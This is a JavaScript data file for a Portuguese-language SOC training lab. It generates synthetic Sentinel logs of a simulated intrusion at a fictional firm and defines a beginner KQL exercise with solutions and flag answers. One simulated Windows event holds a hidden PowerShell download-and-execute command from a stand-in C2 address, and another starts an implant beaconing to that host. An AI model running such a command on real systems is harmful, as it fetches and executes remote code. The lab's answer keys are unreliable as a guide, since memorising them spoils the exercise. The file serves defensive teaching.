/* Cyber Visual — data/labs/kql-basico.js
   Trilha SIEM, lab 1: primeiras consultas KQL no Microsoft Sentinel (tabela, take, count, ago, where,
   project, sort). O terminal é o console KQL simulado (js/kql.js, lab.shell = 'kql').
   Formato: ver data/labs/terminal.js. No cfg, tables = { Nome: { d, cols: { Coluna: tipo }, rows } }.

   Este arquivo também define window.CVAuroraSOC(): o workspace do SOC da Aurora Tech, usado pelos três
   labs de KQL (kql-basico, kql-cacada, kql-incidente). A história é a mesma do Blue team em Linux:
   - 05:40 a 06:20 UTC: força bruta de 203.0.113.77 contra uma só conta na nuvem (carla.mendes), que é bloqueada;
   - 06:30 a 07:02: password spraying de 203.0.113.45 contra 20 contas; a do marcos.alves (fora da política de MFA) cai;
   - 08:13 a 08:19: força bruta por SSH no srv-web a partir de 203.0.113.45; a conta deploy cai às 08:19:49;
   - 08:36: o mesmo IP entra por RDP no PC-VENDAS-03 com a conta do Marcos, baixa um script, cria a conta suporte.ti
     e instala um implante que conversa com o C2 198.51.100.23 na porta 4444 (o srv-web fala com ele na 443).
   Todos os IPs públicos são de documentação (RFC 5737). Os dados são gerados por código, sempre iguais. */
(function () {
  'use strict';
  window.CVAuroraSOC = function () {
    let seed = 20261203;
    const rnd = () => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed / 4294967296; };
    const pick = a => a[Math.floor(rnd() * a.length)];
    const D = (day, h, m, s) => new Date(Date.UTC(2026, 11, day, h, m, s || 0));
    const iso = d => d.toISOString().replace(/\.000Z$/, 'Z');
    const add = (d, sec) => new Date(d.getTime() + sec * 1000);
    const byTime = k => (a, b) => a[k] < b[k] ? -1 : a[k] > b[k] ? 1 : 0;
    const dom = '@aurora-tech.com';
    const NAMES = ['ana.souza', 'bruno.lima', 'carla.mendes', 'marcos.alves', 'joao.pereira', 'beatriz.costa', 'rafael.santos', 'juliana.rocha', 'pedro.oliveira', 'larissa.melo',
      'thiago.nunes', 'fernanda.dias', 'lucas.martins', 'camila.freitas', 'diego.ramos', 'patricia.gomes', 'rodrigo.barros', 'aline.teixeira', 'vinicius.cardoso', 'sabrina.lopes'];
    const APPS = ['Microsoft Teams', 'Office 365 Exchange Online', 'Microsoft 365', 'SharePoint Online', 'OneDrive', 'Azure Portal'];
    const OFFICE = '192.0.2.80', HOME = ['192.0.2.140', '192.0.2.141', '192.0.2.152'];
    const BAD = 'Invalid username or password or Invalid on-premise username or password.';
    const LOCK = 'Account is locked because user tried to sign in too many times with an incorrect user ID or password.';

    /* ---------- SigninLogs (Microsoft Entra ID) ---------- */
    const S = [];
    const sign = (t, user, ip, rt, app, loc, ca) => S.push({
      TimeGenerated: iso(t), UserPrincipalName: user + dom, IPAddress: ip, ResultType: String(rt),
      ResultDescription: rt === 50126 ? BAD : rt === 50053 ? LOCK : '', AppDisplayName: app, Location: loc,
      ConditionalAccessStatus: ca || (rt === 0 ? 'success' : 'notApplied')
    });
    /* ontem (2/12), expediente normal */
    for (let i = 0; i < 34; i++) sign(add(D(2, 8, 0), Math.floor(rnd() * 10.5 * 3600)), pick(NAMES), rnd() < 0.8 ? OFFICE : pick(HOME), 0, pick(APPS), 'BR');
    /* hoje: início do expediente */
    for (let i = 0; i < 66; i++) {
      const u = pick(NAMES.filter(n => n !== 'carla.mendes'));
      sign(add(D(3, 7, 0), Math.floor(rnd() * 295 * 60)), u, rnd() < 0.8 ? OFFICE : pick(HOME), 0, pick(APPS), 'BR');
    }
    /* erros de digitação de verdade: uma falha e o acerto logo depois */
    [['juliana.rocha', 8, 4], ['pedro.oliveira', 8, 37], ['ana.souza', 9, 12], ['thiago.nunes', 10, 3], ['ana.souza', 11, 20]].forEach(([u, h, m]) => {
      sign(D(3, h, m, 10), u, OFFICE, 50126, 'Microsoft Teams', 'BR');
      sign(D(3, h, m, 41), u, OFFICE, 0, 'Microsoft Teams', 'BR');
    });
    /* força bruta: 203.0.113.77 contra uma conta só, até o bloqueio */
    for (let k = 0; k < 30; k++) sign(add(D(3, 5, 40), k * 75 + Math.floor(rnd() * 20)), 'carla.mendes', '203.0.113.77', k < 26 ? 50126 : 50053, 'Office 365 Exchange Online', 'DE');
    /* password spraying: 203.0.113.45, uma ou duas senhas comuns contra cada conta */
    NAMES.forEach((u, k) => sign(add(D(3, 6, 30), k * 60 + Math.floor(rnd() * 30)), u, '203.0.113.45', 50126, 'Office 365 Exchange Online', 'NL'));
    ['ana.souza', 'joao.pereira', 'beatriz.costa', 'lucas.martins', 'camila.freitas', 'diego.ramos', 'rodrigo.barros'].forEach((u, k) => sign(add(D(3, 6, 52), k * 80), u, '203.0.113.45', 50126, 'Office 365 Exchange Online', 'NL'));
    sign(D(3, 7, 2, 17), 'marcos.alves', '203.0.113.45', 0, 'Office 365 Exchange Online', 'NL', 'notApplied');
    sign(D(3, 7, 5, 40), 'marcos.alves', '203.0.113.45', 0, 'Microsoft 365', 'NL', 'notApplied');
    sign(D(3, 7, 40, 12), 'marcos.alves', '203.0.113.45', 0, 'SharePoint Online', 'NL', 'notApplied');
    /* o Marcos de verdade chega ao escritório (o login dele também passa sem MFA: a conta ficou fora da política) */
    sign(D(3, 9, 10, 3), 'marcos.alves', OFFICE, 0, 'Microsoft Teams', 'BR', 'notApplied');
    sign(D(3, 9, 11, 30), 'marcos.alves', OFFICE, 0, 'Office 365 Exchange Online', 'BR', 'notApplied');
    S.sort(byTime('TimeGenerated'));

    /* ---------- Syslog (servidores Linux) ---------- */
    const Y = [];
    const sys = (t, comp, fac, proc, msg) => Y.push({ TimeGenerated: iso(t), Computer: comp, Facility: fac, SeverityLevel: /Failed|Invalid|NOT in sudoers/.test(msg) ? 'warning' : 'info', ProcessName: proc, SyslogMessage: msg });
    for (let h = 18; h < 24; h += 2) sys(D(2, h, 0, 1), 'srv-web', 'cron', 'CRON', 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)');
    for (let m = 6 * 60; m < 12 * 60; m += 30) {
      sys(D(3, 0, m, 1), 'srv-web', 'cron', 'CRON', 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)');
      sys(D(3, 0, m + 15, 1), 'srv-db', 'cron', 'CRON', 'pam_unix(cron:session): session opened for user postgres(uid=114) by (uid=0)');
    }
    sys(D(3, 7, 31, 4), 'srv-db', 'authpriv', 'sshd', 'Accepted publickey for bruno from 10.0.50.20 port 50544 ssh2: ED25519 SHA256:Hq2Lm8vRt5Xc1pWz9KbN3yFs6Dj0Ae7Ug4Io2Pk8Lq0');
    sys(D(3, 8, 7, 12), 'srv-web', 'authpriv', 'sshd', 'Accepted publickey for ana from 10.0.50.12 port 40122 ssh2: ED25519 SHA256:q3Xv8sKpLw0mN4tRb7YcE1uHf9dZ2aJ6gWkVx5oPiQs');
    sys(D(3, 8, 7, 12), 'srv-web', 'authpriv', 'sshd', 'pam_unix(sshd:session): session opened for user ana(uid=1000) by (uid=0)');
    const tries = ['root', 'root', '*admin', 'root', '*test', 'root', '*oracle', 'root', '*ubuntu', 'root', 'deploy', 'root', '*admin', 'root', 'deploy', 'root', '*git', 'root'];
    let t = D(3, 8, 13, 5);
    tries.forEach((u, k) => {
      const port = 51200 + k * 7;
      if (u[0] === '*') { sys(t, 'srv-web', 'authpriv', 'sshd', `Invalid user ${u.slice(1)} from 203.0.113.45 port ${port}`); t = add(t, 1); }
      sys(t, 'srv-web', 'authpriv', 'sshd', `Failed password for ${u[0] === '*' ? 'invalid user ' + u.slice(1) : u} from 203.0.113.45 port ${port} ssh2`);
      t = add(t, 14);
    });
    sys(D(3, 8, 18, 2), 'srv-web', 'authpriv', 'sshd', 'Failed password for root from 203.0.113.77 port 60011 ssh2');
    sys(D(3, 8, 18, 4), 'srv-web', 'authpriv', 'sshd', 'Invalid user admin from 203.0.113.77 port 60019');
    sys(D(3, 8, 18, 5), 'srv-web', 'authpriv', 'sshd', 'Failed password for invalid user admin from 203.0.113.77 port 60019 ssh2');
    sys(D(3, 8, 19, 40), 'srv-web', 'authpriv', 'sshd', 'Failed password for deploy from 203.0.113.45 port 52004 ssh2');
    sys(D(3, 8, 19, 49), 'srv-web', 'authpriv', 'sshd', 'Accepted password for deploy from 203.0.113.45 port 52011 ssh2');
    sys(D(3, 8, 19, 49), 'srv-web', 'authpriv', 'sshd', 'pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)');
    sys(D(3, 8, 21, 24), 'srv-web', 'authpriv', 'sudo', 'ana : TTY=pts/0 ; PWD=/home/ana ; USER=root ; COMMAND=/usr/bin/apt update');
    sys(D(3, 8, 23, 51), 'srv-web', 'authpriv', 'sudo', 'deploy : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash');
    sys(D(3, 8, 39, 2), 'srv-web', 'authpriv', 'sshd', 'pam_unix(sshd:session): session closed for user deploy');
    sys(D(3, 8, 58, 40), 'srv-web', 'authpriv', 'sshd', 'pam_unix(sshd:session): session closed for user ana');
    Y.sort(byTime('TimeGenerated'));

    /* ---------- SecurityEvent (Windows) ---------- */
    const W = [];
    const ACT = { 4624: 'An account was successfully logged on.', 4625: 'An account failed to log on.', 4634: 'An account was logged off.', 4688: 'A new process has been created.', 4720: 'A user account was created.', 4732: 'A member was added to a security-enabled local group.' };
    const ev = (t, comp, id, acc, o) => W.push(Object.assign({ TimeGenerated: iso(t), Computer: comp, EventID: id, Activity: `${id} - ${ACT[id]}`, Account: acc, LogonType: null, IpAddress: '', NewProcessName: '', CommandLine: '', TargetAccount: '', MemberName: '' }, o || {}));
    const PCS = { 'ana.souza': 'PC-SEG-01', 'bruno.lima': 'PC-SEG-02', 'marcos.alves': 'PC-VENDAS-03', 'joao.pereira': 'PC-VENDAS-01', 'beatriz.costa': 'PC-FIN-01', 'rafael.santos': 'PC-FIN-02', 'juliana.rocha': 'PC-RH-01', 'pedro.oliveira': 'PC-VENDAS-02' };
    const PROCS = ['C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', 'C:\\Users\\Public\\..\\AppData\\Local\\Microsoft\\Teams\\ms-teams.exe', 'C:\\Windows\\explorer.exe', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE'];
    Object.entries(PCS).forEach(([u, pc], k) => {
      if (u === 'marcos.alves') return;
      const t0 = add(D(3, 7, 5), k * 9 * 60 + Math.floor(rnd() * 300));
      ev(t0, pc, 4624, 'AURORA\\' + u, { LogonType: 2, IpAddress: '127.0.0.1' });
      for (let j = 0; j < 4; j++) { const p = pick(PROCS); ev(add(t0, 40 + j * 600 + Math.floor(rnd() * 300)), pc, 4688, 'AURORA\\' + u, { NewProcessName: p.replace('\\Users\\Public\\..', '\\Users\\' + u), CommandLine: '"' + p.split('\\').pop() + '"' }); }
      ev(add(t0, 3600 + Math.floor(rnd() * 600)), 'SRV-ARQ01', 4624, 'AURORA\\' + u, { LogonType: 3, IpAddress: '10.0.50.' + (30 + k) });
      ev(add(t0, 5400 + Math.floor(rnd() * 600)), 'SRV-ARQ01', 4634, 'AURORA\\' + u, { LogonType: 3 });
    });
    ev(D(3, 7, 58, 12), 'PC-RH-01', 4625, 'AURORA\\juliana.rocha', { LogonType: 2, IpAddress: '127.0.0.1' });
    ev(D(3, 9, 40, 3), 'PC-FIN-02', 4625, 'AURORA\\rafael.santos', { LogonType: 2, IpAddress: '127.0.0.1' });
    for (let h = 7; h < 12; h++) ev(D(3, h, 0, 5), 'DC01', 4624, 'AURORA\\svc-backup', { LogonType: 5, IpAddress: '-' });
    /* o ataque: RDP exposto no PC-VENDAS-03 */
    ev(D(3, 8, 35, 2), 'PC-VENDAS-03', 4625, 'PC-VENDAS-03\\Administrator', { LogonType: 10, IpAddress: '203.0.113.45' });
    ev(D(3, 8, 35, 9), 'PC-VENDAS-03', 4625, 'PC-VENDAS-03\\Administrator', { LogonType: 10, IpAddress: '203.0.113.45' });
    ev(D(3, 8, 36, 44), 'PC-VENDAS-03', 4624, 'AURORA\\marcos.alves', { LogonType: 10, IpAddress: '203.0.113.45' });
    ev(D(3, 8, 41, 15), 'PC-VENDAS-03', 4688, 'AURORA\\marcos.alves', { NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.23/a.ps1\')"' });
    ev(D(3, 8, 44, 2), 'PC-VENDAS-03', 4720, 'AURORA\\marcos.alves', { TargetAccount: 'PC-VENDAS-03\\suporte.ti' });
    ev(D(3, 8, 44, 10), 'PC-VENDAS-03', 4732, 'AURORA\\marcos.alves', { TargetAccount: 'PC-VENDAS-03\\Administrators', MemberName: 'PC-VENDAS-03\\suporte.ti' });
    ev(D(3, 8, 46, 30), 'PC-VENDAS-03', 4688, 'AURORA\\marcos.alves', { NewProcessName: 'C:\\Users\\Public\\svchost32.exe', CommandLine: 'C:\\Users\\Public\\svchost32.exe -c 198.51.100.23:4444' });
    ev(D(3, 8, 52, 0), 'PC-VENDAS-03', 4634, 'AURORA\\marcos.alves', { LogonType: 10 });
    ev(D(3, 9, 8, 31), 'PC-VENDAS-03', 4624, 'AURORA\\marcos.alves', { LogonType: 2, IpAddress: '127.0.0.1' });
    ev(D(3, 9, 9, 2), 'PC-VENDAS-03', 4688, 'AURORA\\marcos.alves', { NewProcessName: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', CommandLine: '"OUTLOOK.EXE"' });
    W.sort(byTime('TimeGenerated'));

    /* ---------- DeviceNetworkEvents (Defender for Endpoint) ---------- */
    const N = [];
    const net = (t, dev, act, ip, port, proc, acc) => N.push({ Timestamp: iso(t), DeviceName: dev, ActionType: act, RemoteIP: ip, RemotePort: port, LocalIP: { 'srv-web': '10.0.10.5', 'pc-vendas-03': '10.0.50.43' }[dev] || '10.0.50.' + (60 + dev.length), InitiatingProcessFileName: proc, InitiatingProcessAccountName: acc });
    const DEVS = ['pc-seg-01', 'pc-seg-02', 'pc-vendas-01', 'pc-vendas-03', 'pc-fin-01', 'pc-rh-01', 'srv-web'];
    const OK = [['msedge.exe', '192.0.2.31', 443], ['ms-teams.exe', '192.0.2.33', 443], ['OneDrive.exe', '192.0.2.35', 443], ['OUTLOOK.EXE', '192.0.2.36', 443], ['svchost.exe', '10.0.50.5', 53], ['msedge.exe', '198.51.100.71', 443], ['chrome.exe', '198.51.100.74', 80]];
    for (let i = 0; i < 62; i++) {
      const dev = pick(DEVS), t1 = add(D(3, 7, 0), Math.floor(rnd() * 295 * 60));
      if (dev === 'srv-web') net(t1, dev, 'ConnectionSuccess', pick(['192.0.2.60', '192.0.2.61']), 443, 'apt', 'root');
      else { const o = pick(OK); net(t1, dev, rnd() < 0.08 ? 'ConnectionFailed' : 'ConnectionSuccess', o[1], o[2], o[0], dev.slice(3).replace('-0', '')); }
    }
    net(D(3, 8, 19, 49), 'srv-web', 'InboundConnectionAccepted', '203.0.113.45', 52011, 'sshd', 'root');
    for (let m = 31; m < 4 * 60; m += 10) net(add(D(3, 8, m), Math.floor(rnd() * 4)), 'srv-web', 'ConnectionSuccess', '198.51.100.23', 443, 'dbus-update', 'root');
    net(D(3, 8, 36, 40), 'pc-vendas-03', 'InboundConnectionAccepted', '203.0.113.45', 50433, 'svchost.exe', 'network service');
    net(D(3, 8, 41, 16), 'pc-vendas-03', 'ConnectionSuccess', '198.51.100.23', 80, 'powershell.exe', 'marcos.alves');
    for (let m = 46; m < 4 * 60; m += 5) net(add(D(3, 8, m, 35), Math.floor(rnd() * 3)), 'pc-vendas-03', 'ConnectionSuccess', '198.51.100.23', 4444, 'svchost32.exe', 'marcos.alves');
    N.sort(byTime('Timestamp'));

    /* ---------- ThreatIntelligenceIndicator ---------- */
    const TI = [
      ['2026-11-28T10:00:00Z', '203.0.113.45', 'Botnet', 'Password spray and SSH brute force source', 80],
      ['2026-11-30T14:20:00Z', '203.0.113.77', 'Botnet', 'Credential brute force against Microsoft 365', 70],
      ['2026-12-01T09:12:00Z', '198.51.100.23', 'C2', 'Command and control server (ports 443, 4444)', 90],
      ['2026-11-15T08:00:00Z', '203.0.113.200', 'Phishing', 'Hosts credential phishing pages', 60],
      ['2026-11-20T17:45:00Z', '192.0.2.250', 'MaliciousUrl', 'Malware download site', 75],
      ['2026-11-25T11:30:00Z', '198.51.100.99', 'Proxy', 'Anonymizing proxy exit node', 40]
    ].map(([tg, ip, ty, d, c]) => ({ TimeGenerated: tg, NetworkIP: ip, ThreatType: ty, Description: d, ConfidenceScore: c, Active: true, SourceSystem: 'Microsoft Defender Threat Intelligence' }));

    return {
      SigninLogs: { d: 'entradas (logins) no Microsoft Entra ID: quem, de onde e se deu certo', cols: { TimeGenerated: 'datetime', UserPrincipalName: 'string', IPAddress: 'string', ResultType: 'string', ResultDescription: 'string', AppDisplayName: 'string', Location: 'string', ConditionalAccessStatus: 'string' }, rows: S },
      SecurityEvent: { d: 'eventos de segurança do Windows (4624, 4625, 4688, 4720, 4732...)', cols: { TimeGenerated: 'datetime', Computer: 'string', EventID: 'int', Activity: 'string', Account: 'string', LogonType: 'int', IpAddress: 'string', NewProcessName: 'string', CommandLine: 'string', TargetAccount: 'string', MemberName: 'string' }, rows: W },
      Syslog: { d: 'logs dos servidores Linux (srv-web, srv-db): sshd, sudo, cron', cols: { TimeGenerated: 'datetime', Computer: 'string', Facility: 'string', SeverityLevel: 'string', ProcessName: 'string', SyslogMessage: 'string' }, rows: Y },
      DeviceNetworkEvents: { d: 'conexões de rede vistas pelo Defender for Endpoint', cols: { Timestamp: 'datetime', DeviceName: 'string', ActionType: 'string', RemoteIP: 'string', RemotePort: 'int', LocalIP: 'string', InitiatingProcessFileName: 'string', InitiatingProcessAccountName: 'string' }, rows: N },
      ThreatIntelligenceIndicator: { d: 'indicadores de ameaça (IPs maliciosos conhecidos)', cols: { TimeGenerated: 'datetime', NetworkIP: 'string', ThreatType: 'string', Description: 'string', ConfidenceScore: 'int', Active: 'bool', SourceSystem: 'string' }, rows: TI }
    };
  };

  const T = window.CVAuroraSOC();
  const S = T.SigninLogs.rows, NOW = Date.parse('2026-12-03T12:00:00Z');
  const nFail45 = S.filter(r => r.IPAddress === '203.0.113.45' && r.ResultType !== '0').length;
  const n1d = S.filter(r => Date.parse(r.TimeGenerated) > NOW - 864e5).length;
  const norm = s => String(s || '').normalize('NFD').replace(/[\u0300-\u036f]/g, '').toLowerCase().replace(/^cv\{|\}$/g, '').trim();
  const has = (c, col) => (c.cols || []).includes(col);
  const fails = c => (c.rows || []).length > 0 && has(c, 'ResultType') && c.rows.every(r => r.ResultType !== '0');

  window.LABS = window.LABS || [];
  window.LABS.push({
    id: 'kql-basico', mod: 'siem', n: 1, ic: 'query', shell: 'kql',
    title: 'Primeiras consultas no SIEM',
    lede: 'Primeiro dia no SOC da Aurora Tech. O Microsoft Sentinel junta os logs da empresa num workspace, e você vai consultá-los em KQL: listar tabelas, espiar linhas, filtrar, escolher colunas e ordenar.',
    min: 15, lvl: 'Iniciante',
    cmds: ['search * | distinct $table', 'tables', 'SigninLogs', '| take 10', '| count', '| where', 'ago(1d)', '| project', '| sort by', 'submit'],
    cfg: { user: 'ana', host: 'law-aurora-soc', prompt: 'KQL>', now: '2026-12-03T12:00:00Z', tables: T },
    tasks: [
      { t: 'O que tem no workspace?', sol: 'search * | distinct $table',
        d: 'No Sentinel, os logs ficam num <b>workspace do Log Analytics</b>, organizados em <b>tabelas</b>: uma para logins na nuvem, outra para eventos do Windows, outra para logs do Linux, e assim por diante. O portal lista as tabelas no painel da esquerda; por consulta, procure em todas (<code>search *</code>) e mostre, sem repetir, de qual tabela veio cada linha (a coluna <code>$table</code>): <code>search * | distinct $table</code>. Neste simulador, <code>tables</code> é um atalho que mostra também o que cada tabela guarda. (O <code>.show tables</code> que aparece em tutoriais é do Azure Data Explorer e não roda no Log Analytics.)',
        hint: 'search * | distinct $table   (ou o atalho do simulador: tables)',
        ok: c => c.ok && (/^tables$/i.test(c.line) || (/^(search|union)\b/.test(c.line) && /distinct/.test(c.line))) && /SigninLogs/.test(c.out) },
      { t: 'Espiar uma tabela', sol: 'SigninLogs | take 10',
        d: 'Toda consulta KQL começa pelo <b>nome da tabela</b>. Depois vem o <b>pipe</b> <code>|</code>, que passa o resultado para o próximo operador, como no Linux. <code>take 10</code> mostra só 10 linhas: é o jeito seguro de conhecer uma tabela sem despejar milhares de registros. Tente <code>SigninLogs | take 10</code>. A <b>SigninLogs</b> guarda cada entrada (login) no Microsoft Entra ID: quem, de qual IP, em qual aplicativo e o resultado.',
        hint: 'SigninLogs | take 10 (o nome da tabela tem S e L maiúsculos: KQL diferencia maiúsculas).',
        ok: c => c.ok && /\b(take|limit)\b/.test(c.line) && has(c, 'UserPrincipalName') && c.rows.length > 0 && c.rows.length <= 10 },
      { t: 'Quantos registros?', sol: 'SigninLogs | count',
        d: 'Antes de filtrar, vale saber o tamanho do que você tem. O operador <code>count</code> devolve o número de linhas: <code>SigninLogs | count</code>.',
        hint: 'SigninLogs | count',
        ok: c => c.ok && /\|\s*count\s*$/.test(c.line) && has(c, 'Count') && c.rows[0].Count === S.length },
      { t: 'Só as últimas 24 horas', sol: 'SigninLogs | where TimeGenerated > ago(1d) | count',
        d: 'Todo registro tem a coluna <b>TimeGenerated</b> (quando o log chegou, em UTC). Investigação quase sempre começa por uma janela de tempo. <code>ago(1d)</code> quer dizer “agora menos 1 dia” (também vale <code>ago(2h)</code>, <code>ago(30m)</code>). O operador <code>where</code> filtra as linhas: <code>SigninLogs | where TimeGenerated &gt; ago(1d) | count</code>. Compare com o total da missão anterior.',
        hint: 'SigninLogs | where TimeGenerated > ago(1d) | count',
        ok: c => c.ok && /ago\(\s*(1d|24h)\s*\)/.test(c.line) && has(c, 'Count') && c.rows[0].Count === n1d },
      { t: 'Filtrar as falhas', sol: 'SigninLogs | where ResultType != "0"',
        d: 'A coluna <b>ResultType</b> diz como o login terminou: <code>"0"</code> é sucesso; qualquer outro código é erro. Na SigninLogs do Sentinel essa coluna é do tipo <b>string</b> (texto), por isso o código vai entre aspas. Os mais comuns em ataques: <code>50126</code> (usuário ou senha inválidos) e <code>50053</code> (conta bloqueada por excesso de tentativas). Liste as falhas: <code>SigninLogs | where ResultType != "0"</code>. <code>!=</code> é “diferente de”; para “igual a” use <code>==</code> (dois sinais de igual).',
        hint: 'SigninLogs | where ResultType != "0"  (com aspas: no Sentinel, ResultType é texto)',
        ok: c => c.ok && fails(c) && has(c, 'AppDisplayName') },
      { t: 'Só as colunas que importam', sol: 'SigninLogs | where ResultType != "0" | project TimeGenerated, UserPrincipalName, IPAddress, ResultType',
        d: 'Tabelas reais têm dezenas de colunas. <code>project</code> escolhe quais mostrar e em que ordem, separadas por vírgula. Repita o filtro e acrescente <code>| project TimeGenerated, UserPrincipalName, IPAddress, ResultType</code>. Fica muito mais fácil de ler.',
        hint: 'SigninLogs | where ResultType != "0" | project TimeGenerated, UserPrincipalName, IPAddress, ResultType',
        ok: c => c.ok && /\|\s*project\b/.test(c.line) && fails(c) && has(c, 'UserPrincipalName') && has(c, 'IPAddress') && c.cols.length <= 5 },
      { t: 'Mais recentes primeiro', sol: 'SigninLogs | where ResultType != "0" | project TimeGenerated, UserPrincipalName, IPAddress, ResultType | sort by TimeGenerated desc',
        d: '<code>sort by Coluna desc</code> ordena do maior para o menor (<code>asc</code> faz o contrário; <code>order by</code> é a mesma coisa). Para horários, <code>desc</code> põe o mais recente no topo. Acrescente <code>| sort by TimeGenerated desc</code> à consulta anterior (a seta ↑ traz a consulta de volta).',
        hint: 'Aperte ↑ para trazer a consulta anterior e acrescente: | sort by TimeGenerated desc',
        ok: c => c.ok && /\|\s*(sort|order) by TimeGenerated\b/.test(c.line) && fails(c) && c.rows.length > 1 && c.rows.every((r, i) => !i || r.TimeGenerated <= c.rows[i - 1].TimeGenerated) },
      { t: 'Um IP na mira', sol: 'SigninLogs | where IPAddress == "203.0.113.45" and ResultType != "0" | count',
        d: 'Um IP aparece demais nas falhas: <b>203.0.113.45</b>. Junte duas condições com <code>and</code> e conte: <code>SigninLogs | where IPAddress == "203.0.113.45" and ResultType != "0" | count</code>. Texto, como um IP, vai <b>entre aspas</b>.',
        hint: 'SigninLogs | where IPAddress == "203.0.113.45" and ResultType != "0" | count',
        ok: c => c.ok && /203\.0\.113\.45/.test(c.line) && has(c, 'Count') && c.rows[0].Count === nFail45 },
      { t: 'Quantas falhas desse IP?', sol: `submit CV{${nFail45}}`, flag: true, ans: true,
        d: 'Quantas entradas com falha vieram de 203.0.113.45? Responda com o número: <code>submit CV{numero}</code>.',
        hint: 'É o Count da consulta anterior.',
        ok: c => norm(c.flag) === String(nFail45) },
      { t: 'Enviar a flag', sol: 'submit CV{carla.mendes@aurora-tech.com}', flag: true,
        d: 'Uma conta chegou a ser <b>bloqueada</b> (ResultType <code>50053</code>). Descubra qual com uma consulta sua, por exemplo filtrando <code>where ResultType == "50053"</code> e usando <code>project</code>, e envie o UserPrincipalName: <code>submit CV{usuario@aurora-tech.com}</code>.',
        hint: 'SigninLogs | where ResultType == "50053" | project TimeGenerated, UserPrincipalName, IPAddress',
        ok: c => ['carla.mendes@aurora-tech.com', 'carla.mendes'].includes(norm(c.flag)) }
    ],
    end: 'Você já fala o básico de KQL: <b>tabela</b>, <code>|</code>, <code>take</code>, <code>count</code>, <code>where</code> (com <code>==</code>, <code>!=</code>, <code>and</code> e <code>ago()</code>), <code>project</code> e <code>sort by</code>. No SC-900, o Microsoft Sentinel aparece como SIEM e SOAR na nuvem: os <b>conectores de dados</b> trazem os logs para o <b>workspace do Log Analytics</b>, e é com KQL que se caça, se monta pasta de trabalho (workbook) e se escrevem as <b>regras de análise</b>. No CySA+, ler e filtrar logs num SIEM é tarefa diária do analista. Nos próximos labs, você usa isso para caçar o ataque.'
  });
})();
